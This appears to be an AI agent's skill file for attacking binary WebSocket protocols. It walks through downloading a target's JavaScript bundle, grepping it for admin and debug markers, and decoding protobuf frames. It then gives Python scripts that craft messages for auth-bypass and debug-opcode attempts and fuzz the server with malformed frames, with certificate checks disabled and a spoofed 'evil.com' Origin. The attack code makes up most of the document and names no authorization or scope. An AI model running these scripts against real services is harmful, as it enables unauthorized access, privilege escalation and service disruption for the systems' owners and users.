---
name: proto-decode
description: "Invoke this skill when a target uses binary WebSocket (protobuf, msgpack, custom binary) protocol. Reverses the schema from JS bundles, crafts valid messages, and tests auth bypass / privilege escalation via crafted binary frames."
---

# proto-decode: reverse binary WebSocket protocol

## When to use

- WebSocket connection found but protocol is binary (not JSON)
- JS bundle is available at target URL
- Need to craft valid protobuf/msgpack messages for auth bypass, privilege escalation, or fuzzing

## Step 1 — Download & analyze JS bundle

```bash
TARGET_URL="https://example.com"
BUNDLE_URL="$TARGET_URL/assets/index.js"  # find from page source or /play/assets/

# Download bundle
curl -sL "$BUNDLE_URL" -o /tmp/bundle.js
echo "[*] Bundle size: $(wc -c < /tmp/bundle.js) bytes"

# Extract protobuf field names (common patterns)
grep -oE '"[a-zA-Z_][a-zA-Z0-9_]{2,30}"' /tmp/bundle.js | sort -u | head -60

# Find message type constants
grep -oE '(0x[0-9a-f]{2,4}|[0-9]+)\s*[:=]\s*"[a-zA-Z]' /tmp/bundle.js | head -40

# Find operation codes
grep -oE '(op|type|cmd|action|msg_type)\s*[=:]\s*[0-9]+' /tmp/bundle.js | sort -u | head -30

# Find debug/admin markers
grep -iE '(debug|admin|cheat|gm|god|grant|permission|boss|hack)' /tmp/bundle.js | head -20
```

## Step 2 — Identify protobuf encoding

```bash
# Capture a real WebSocket frame via browser DevTools (copy as hex)
# Decode raw hex to understand structure
echo -n "HEXSTRING" | xxd -r -p | protoc --decode_raw 2>/dev/null

# OR use python to decode raw bytes
python3 - <<'EOF'
import sys

def decode_varint(data, pos):
    result = 0
    shift = 0
    while True:
        b = data[pos]; pos += 1
        result |= (b & 0x7F) << shift
        if not (b & 0x80): break
        shift += 7
    return result, pos

def decode_proto(data):
    pos = 0
    while pos < len(data):
        tag_wire, pos = decode_varint(data, pos)
        field = tag_wire >> 3
        wire = tag_wire & 7
        if wire == 0:   # varint
            val, pos = decode_varint(data, pos)
            print(f"  field {field} (varint): {val}")
        elif wire == 2: # length-delimited
            ln, pos = decode_varint(data, pos)
            val = data[pos:pos+ln]; pos += ln
            try: print(f"  field {field} (string): {val.decode()}")
            except: print(f"  field {field} (bytes): {val.hex()}")
        else:
            print(f"  field {field} wire={wire} (unsupported)")
            break

# Replace with actual captured frame bytes (hex)
frame_hex = "REPLACE_WITH_HEX"
decode_proto(bytes.fromhex(frame_hex))
EOF
```

## Step 3 — Craft test messages

```python
#!/usr/bin/env python3
"""proto-craft.py — craft protobuf messages for WebSocket testing"""
import struct, asyncio, ssl

def encode_varint(n):
    buf = b""
    while True:
        b = n & 0x7F
        n >>= 7
        if n: buf += bytes([b | 0x80])
        else: return buf + bytes([b])

def proto_string(field, s):
    """field N = string s"""
    s = s.encode() if isinstance(s, str) else s
    tag = encode_varint((field << 3) | 2)
    return tag + encode_varint(len(s)) + s

def proto_varint(field, n):
    """field N = varint n"""
    return encode_varint((field << 3) | 0) + encode_varint(n)

def ws_frame(payload, opcode=2, mask=True):
    """Build WebSocket binary frame with masking"""
    import os
    fin_op = 0x80 | opcode
    plen = len(payload)
    if plen < 126:
        hdr = bytes([fin_op, 0x80 | plen])
    elif plen < 65536:
        hdr = bytes([fin_op, 0xFE]) + struct.pack(">H", plen)
    else:
        hdr = bytes([fin_op, 0xFF]) + struct.pack(">Q", plen)
    if mask:
        mkey = os.urandom(4)
        masked = bytes(b ^ mkey[i%4] for i, b in enumerate(payload))
        return hdr + mkey + masked
    return hdr + payload

async def test_ws(host, port, path, messages, use_ssl=True):
    """Connect and send crafted messages"""
    import websockets
    scheme = "wss" if use_ssl else "ws"
    uri = f"{scheme}://{host}:{port}{path}"
    ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE
    
    async with websockets.connect(uri, ssl=ssl_ctx if use_ssl else None,
                                   additional_headers={"Origin": "null"}) as ws:
        print(f"[+] Connected to {uri}")
        for name, msg in messages:
            await ws.send(msg)
            print(f"[*] Sent: {name} ({len(msg)} bytes)")
            try:
                resp = await asyncio.wait_for(ws.recv(), timeout=3)
                print(f"[+] Response: {resp.hex() if isinstance(resp, bytes) else resp}")
            except asyncio.TimeoutError:
                print("[-] No response (timeout)")

# Example: test auth bypass by omitting auth fields
keepalive = proto_varint(1, 0)                        # c2 type=0x00 (keepalive)
auth_omit = proto_string(2, "tt.online.guest") + proto_varint(3, 1)  # token + skip auth field
debug_op  = proto_varint(1, 99) + proto_string(5, "/gm")            # try debug opcode

messages = [
    ("keepalive",   keepalive),
    ("auth-bypass", auth_omit),
    ("debug-op",    debug_op),
]

# asyncio.run(test_ws("ws.TARGET.com", 8443, "/ws", messages))
```

## Step 4 — Install websockets if missing

```bash
pip install websockets --break-system-packages -q 2>/dev/null || \
  python3 -m pip install websockets -q
```

## Step 5 — Fuzz binary protocol

```bash
python3 - <<'EOF'
import asyncio, ssl, websockets, itertools

async def fuzz(uri):
    ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE
    cases = [
        b"",                          # empty
        b"\x00" * 100,               # null flood
        b"\xff" * 10,                # high bytes
        b"\x0a\x00",                 # field 1 string len=0
        b"\x08\xff\xff\xff\xff\x0f", # field 1 varint max
        b"\x0a" + b"A"*65535,        # oversized string
    ]
    async with websockets.connect(uri, ssl=ssl_ctx,
                                   additional_headers={"Origin":"evil.com"}) as ws:
        for case in cases:
            try:
                await ws.send(case)
                r = await asyncio.wait_for(ws.recv(), 2)
                print(f"[+] {case.hex()[:20]} → {r.hex()[:40] if isinstance(r,bytes) else r[:40]}")
            except Exception as e:
                print(f"[-] {case.hex()[:20]} → {e}")

asyncio.run(fuzz("wss://ws.TARGET.com:8443/ws"))
EOF
```

## Findings to report

After analysis, record via `record_fact`:
- Protocol type: `protobuf` / `msgpack` / `custom`
- Identified opcodes / message types
- Auth mechanism: token-in-payload / cookie / none
- Any opcode accepting unauthenticated requests
- debugOp / admin command paths found in bundle
